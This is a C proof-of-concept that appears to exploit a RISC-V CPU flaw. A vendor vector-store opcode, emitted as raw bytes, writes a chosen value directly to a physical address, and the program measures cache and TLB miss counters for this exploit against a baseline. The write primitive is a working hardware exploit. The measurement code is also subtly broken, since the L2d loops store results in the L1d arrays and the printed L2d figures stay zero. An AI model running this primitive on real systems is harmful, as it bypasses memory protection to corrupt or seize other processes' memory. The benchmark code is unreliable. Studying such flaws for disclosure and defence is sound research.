// NOTE: compile with any vector extension, e.g., -march="rv64gzve64x"

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

#define ITERATIONS 10000

#define ORIGINAL_VALUE 0xAB
#define INJECTED_VALUE 0xFC
#define SEPERATOR "===================================================\n\n"

uint64_t PHYS_ADDR = 0x0;
uint64_t VIRT_ADDR = 0x0;

size_t get_physical_address(size_t vaddr) {
  if (geteuid() != 0) {
    printf("Getting the physical address requires using sudo/root.\n");
    exit(EXIT_FAILURE);
  }
  int fd = open("/proc/self/pagemap", O_RDONLY);
  uint64_t virtual_addr = (uint64_t)vaddr;
  size_t value = 0;
  off_t offset = (virtual_addr / 4096) * sizeof(value);
  int got = pread(fd, &value, sizeof(value), offset);
  if(got != sizeof(value)) {
      return 0;
  }
  close(fd);
  return (value << 12) | ((size_t)vaddr & 0xFFFULL);
}

static inline void maccess(void *addr) {
  asm volatile("ld a7, (%0)" : : "r"(addr) : "a7", "memory");
}

static inline void mfence() {
  asm volatile ("fence");
}

static inline void flush(void *addr) {
  asm volatile("xor a7, a7, a7\n"
               "add a7, a7, %0\n"
               ".long 0x278800b" // DCACHE.CIVA a7
               :
               : "r"(addr)
               : "a7", "memory");
}

// Flushes virtual address from the I-Cache
static inline void iflush(void* addr) {
    asm volatile("xor a7, a7, a7\n"
                 "add a7, a7, %0\n"
                 ".long 0x308800b" // ICACHE.IVA a7
                 : : "r"(addr) : "a7","memory"); 
}


char __attribute__((aligned(4096))) buffer[2<<20];

static void evict() {
    for (unsigned i = 0; i < sizeof(buffer); i+=4096) {
        maccess(&buffer[i]);
    }
    asm volatile("fence\n\t");
}

void reset_exploit() {
    *(char*)VIRT_ADDR = ORIGINAL_VALUE;
    evict();
    mfence();
}

void run_exploit() {
    asm volatile(
            "vsetvli x0, x0, e16, m1\n\t"
            "vmv.v.x v8, %1\n\t"
            "mv gp, %0\n\t"
            /* vse1024.v v1, 0(gp) */
            ".fill 1, 4, 0xf201f0a7\n\t"
            "fence" :: "r"(PHYS_ADDR), "r"(INJECTED_VALUE) : "a5", "gp");
}

int check_exploit() {
    return *(char*)VIRT_ADDR == INJECTED_VALUE;
}


uint32_t read_pmc_cycles() {
    uint32_t res = 0;
    __asm__ volatile("csrr %0, cycle": "=r"(res));
    return res;
}

uint32_t read_pmc_l1d_write_miss() {
    // only for writes
    uint32_t res = 0;
    __asm__ volatile("csrr %0, hpmcounter17": "=r"(res));
    return res;
}

uint32_t read_pmc_l2d_write_miss() {
    // only for writes
    uint32_t res = 0;
    __asm__ volatile("csrr %0, hpmcounter21": "=r"(res));
    return res;
}

uint32_t read_pmc_dtlb_miss() {
    // only for writes
    uint32_t res = 0;
    __asm__ volatile("csrr %0, hpmcounter6": "=r"(res));
    return res;
}

__attribute__((aligned(4096)))
char eviction_buffer[1048 * 4096];

void tlb_evict() {
    for (size_t i = 0; i < 1048; i++) {
        maccess(eviction_buffer + i * 4096);
    }
    mfence();
}

double avg(uint32_t* a, size_t len) {
    uint64_t sum = 0;
    for (size_t i = 0; i < len; i++) {
        sum += a[i];
    }
    return (double)sum / len;
}

uint32_t sum(uint32_t* a, size_t len) {
    uint64_t sum = 0;
    for (size_t i = 0; i < len; i++) {
        sum += a[i];
    }
    return sum;
}

void dummy() {
    asm volatile(
            "vsetvli x0, x0, e16, m1\n\t"
            "vmv.v.x v8, %1\n\t"
            "mv gp, %0\n\t"
            /* vse1024.v v1, 0(gp) */
            "fence" :: "r"(PHYS_ADDR), "r"(INJECTED_VALUE) : "a5", "gp");
}

int main() {
    memset(buffer, 0xff, sizeof(buffer));

    volatile uint64_t* target = mmap(NULL, sizeof(*target), 
            PROT_READ | PROT_WRITE, 
            MAP_ANONYMOUS | MAP_PRIVATE, 
            -1, 0);
    *target = 0xcaaa;


    VIRT_ADDR = (uint64_t)target;
    PHYS_ADDR = get_physical_address(VIRT_ADDR);

    printf("Virtual address:  %16lx\n", VIRT_ADDR);
    printf("Physical address: %16lx\n\n", PHYS_ADDR);

    
    int baseline_l1d_miss[ITERATIONS] = {0};
    int exploit_l1d_miss[ITERATIONS] = {0};
    for (size_t i = 0; i < ITERATIONS; i++) {
        flush((void*)VIRT_ADDR);
        mfence();
        uint32_t ctr1 = read_pmc_l1d_write_miss();
        mfence();
        dummy();
        mfence();
        uint32_t ctr2 = read_pmc_l1d_write_miss();
        baseline_l1d_miss[i] = ctr2 - ctr1;
    }
    for (size_t i = 0; i < ITERATIONS; i++) {
        flush((void*)VIRT_ADDR);
        uint32_t ctr1 = read_pmc_l1d_write_miss();
        mfence();
        run_exploit();
        mfence();
        uint32_t ctr2 = read_pmc_l1d_write_miss();
        exploit_l1d_miss[i] = ctr2 - ctr1;
    }
    printf(" ===== L1d Misses =====\n");
    printf("baseline: %f\n", avg(baseline_l1d_miss, ITERATIONS));
    printf("exploit: %f\n", avg(exploit_l1d_miss, ITERATIONS));

    int baseline_l2d_miss[ITERATIONS] = {0};
    int exploit_l2d_miss[ITERATIONS] = {0};
    for (size_t i = 0; i < ITERATIONS; i++) {
        flush((void*)VIRT_ADDR);
        mfence();
        uint32_t ctr1 = read_pmc_l2d_write_miss();
        mfence();
        dummy();
        mfence();
        uint32_t ctr2 = read_pmc_l2d_write_miss();
        baseline_l1d_miss[i] = ctr2 - ctr1;
    }
    for (size_t i = 0; i < ITERATIONS; i++) {
        flush((void*)VIRT_ADDR);
        uint32_t ctr1 = read_pmc_l2d_write_miss();
        mfence();
        run_exploit();
        mfence();
        uint32_t ctr2 = read_pmc_l2d_write_miss();
        exploit_l1d_miss[i] = ctr2 - ctr1;
    }
    printf(" ===== L2d Misses =====\n");
    printf("baseline: %f\n", avg(baseline_l2d_miss, ITERATIONS));
    printf("exploit: %f\n", avg(exploit_l2d_miss, ITERATIONS));



    int baseline_tlb_miss[ITERATIONS] = {0};
    int exploit_tlb_miss[ITERATIONS] = {0};
    for (size_t i = 0; i < ITERATIONS; i++) {
        tlb_evict();
        uint32_t ctr1 = read_pmc_dtlb_miss();
        mfence();
        dummy();
        mfence();
        uint32_t ctr2 = read_pmc_dtlb_miss();
        baseline_tlb_miss[i] = ctr2 - ctr1;
    }
    for (size_t i = 0; i < ITERATIONS; i++) {
        tlb_evict();
        uint32_t ctr1 = read_pmc_dtlb_miss();
        mfence();
        run_exploit();
        mfence();
        uint32_t ctr2 = read_pmc_dtlb_miss();
        exploit_tlb_miss[i] = ctr2 - ctr1;
    }
    printf(" ===== dTLB Misses =====\n");
    printf("baseline: %f (sum: %d)\n",
        avg(baseline_tlb_miss, ITERATIONS), sum(baseline_tlb_miss, ITERATIONS));
    printf("exploit: %f (sum: %d)\n",
        avg(exploit_tlb_miss, ITERATIONS), sum(exploit_tlb_miss, ITERATIONS));


    return 0;
}
